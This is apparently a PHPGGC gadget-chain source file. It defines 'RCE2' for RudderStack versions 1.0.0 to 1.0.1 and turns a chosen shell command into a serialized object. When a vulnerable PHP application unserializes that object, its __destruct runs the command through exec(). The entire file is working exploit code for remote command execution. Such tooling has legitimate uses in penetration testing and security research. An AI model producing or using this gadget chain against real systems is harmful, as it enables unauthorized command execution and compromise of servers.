<?php

namespace GadgetChain\RudderStack;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.0.0 <= 1.0.1';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through exec() in a POSIX shell and its output is not returned. It runs once, no exception is thrown and no request is sent.';

    public function generate(array $parameters)
    {
        return new \Rudder_Consumer_ForkCurl($parameters['command']);
    }
}
